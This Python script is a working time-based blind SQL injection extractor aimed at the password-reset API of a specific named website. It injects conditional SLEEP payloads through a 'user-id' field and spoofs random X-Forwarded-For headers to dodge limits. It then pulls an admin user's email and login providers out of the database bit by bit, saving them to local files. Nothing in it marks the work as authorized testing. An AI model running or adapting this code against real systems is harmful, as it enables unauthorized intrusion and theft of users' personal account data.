#!/usr/bin/env python3
"""Robust blind boolean SQLi extractor with per-wave false control to reject server latency spikes."""
import json, time, secrets, urllib.request, urllib.error, concurrent.futures, statistics, sys

BASE = 'https://d.fabrilife.com'
SLEEP_SEC = 0.4
TRUE_T = 4.8
FALSE_T = 3.8
CTRL_MAX = 3.4
CTRL_COND = '(1=0)'

def timed(raw, timeout=45):
    body = json.dumps({'token': 'x_' + secrets.token_hex(4),
                       'password': 'Aa1!' + secrets.token_urlsafe(8),
                       'user-id': {'raw': raw}}).encode()
    xff = '10.%d.%d.%d' % (secrets.randbelow(254)+1, secrets.randbelow(254)+1, secrets.randbelow(254)+1)
    r = urllib.request.Request(BASE + '/api/session/reset_password', data=body,
        headers={'Content-Type': 'application/json', 'User-Agent': 'Mozilla/5.0',
                 'X-Forwarded-For': xff})
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            resp.read()
    except urllib.error.HTTPError as e:
        e.read()
    except Exception:
        return -1.0
    return time.time() - t0

def raw_for(cond):
    return 'IF((%s), SLEEP(%s), 0)' % (cond, SLEEP_SEC)

def run_parallel(conds):
    def one(c):
        return timed(raw_for(c))
    with concurrent.futures.ThreadPoolExecutor(max_workers=len(conds)) as ex:
        return list(ex.map(one, conds))

def wave(conds):
    """Return list of bools for conds, with control-validated retries."""
    for attempt in range(8):
        dts = run_parallel(conds + [CTRL_COND])
        ctrl = dts[-1]
        bits = dts[:-1]
        if ctrl < 0 or ctrl > CTRL_MAX:
            print('  [wave retry %d] ctrl=%.2f dts=%s' % (attempt, ctrl, [round(x,2) for x in bits]), flush=True)
            time.sleep(0.5)
            continue
        out = []
        need = []
        for i, dt in enumerate(bits):
            if dt > TRUE_T:
                out.append(True)
            elif 0 <= dt < FALSE_T:
                out.append(False)
            else:
                out.append(None)
                need.append(i)
        if not need:
            return out
        # resolve ambiguous bits one by one with control
        for i in need:
            out[i] = single(conds[i])
        return out
    raise RuntimeError('wave failed repeatedly: ' + str(conds)[:120])

def single(cond):
    """Single cond with control validation, returns bool."""
    for attempt in range(8):
        d0, ctrl = run_parallel([cond, CTRL_COND])
        if ctrl < 0 or ctrl > CTRL_MAX:
            print('  [single retry %d] ctrl=%.2f d=%.2f' % (attempt, ctrl, d0), flush=True)
            time.sleep(0.5)
            continue
        if d0 > TRUE_T:
            return True
        if 0 <= d0 < FALSE_T:
            return False
        diff = d0 - ctrl
        if diff > 2.4:
            return True
        if diff < 1.5:
            return False
        print('  [single ambiguous] d=%.2f ctrl=%.2f diff=%.2f' % (d0, ctrl, diff), flush=True)
    raise RuntimeError('single failed: ' + cond[:120])

def q(cond):
    return single(cond)

def extract_len(expr, lo=0, hi=512):
    if not single('COALESCE(LENGTH((%s)),0) > 0' % expr):
        return 0
    # exponential search upward for upper bound
    while hi > 0 and single('LENGTH((%s)) > %d' % (expr, hi)):
        lo = hi + 1
        hi *= 2
    while lo < hi:
        mid = (lo + hi) // 2
        if single('LENGTH((%s)) > %d' % (expr, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo

def extract_str(expr, label='', length=None, verify=True):
    if length is None:
        length = extract_len(expr)
    print('[%s] length=%d' % (label, length), flush=True)
    out = []
    for pos in range(1, length + 1):
        conds = ['(ORD(SUBSTRING((%s), %d, 1)) & %d) > 0' % (expr, pos, 1 << b) for b in range(7)]
        bits = wave(conds)
        code = sum((1 << b) for b, on in enumerate(bits) if on)
        ch = chr(code) if code else '?'
        out.append(ch)
        s = ''.join(out)
        print('[%s] %d/%d %r' % (label, pos, length, s), flush=True)
        open('reliable_%s.txt' % label, 'w').write(s)
    s = ''.join(out)
    if verify:
        ok = single('BINARY (%s) = BINARY %s' % (expr, sql_str(s)))
        print('[%s] verification exact match: %s' % (label, ok), flush=True)
    return s

def sql_str(s):
    return "'" + s.replace('\\', '\\\\').replace("'", "''") + "'"

if __name__ == '__main__':
    UID = '13371339'
    res = {}
    email_expr = '(SELECT email FROM core_user WHERE id=%s)' % UID
    # known prefix checks first
    res['email_len_gt0'] = single('LENGTH(%s) > 0' % email_expr)
    print('email len > 0:', res['email_len_gt0'], flush=True)
    email = extract_str(email_expr, 'admin_email')
    res['admin_email'] = email
    json.dump(res, open('admin_reliable2.json', 'w'), indent=1)
    print('DONE_EMAIL', json.dumps(res), flush=True)
    prov_expr = '(SELECT GROUP_CONCAT(provider) FROM auth_identity WHERE user_id=%s)' % UID
    prov = extract_str(prov_expr, 'admin_providers')
    res['admin_providers'] = prov
    json.dump(res, open('admin_reliable2.json', 'w'), indent=1)
    print('DONE_ALL', json.dumps(res), flush=True)
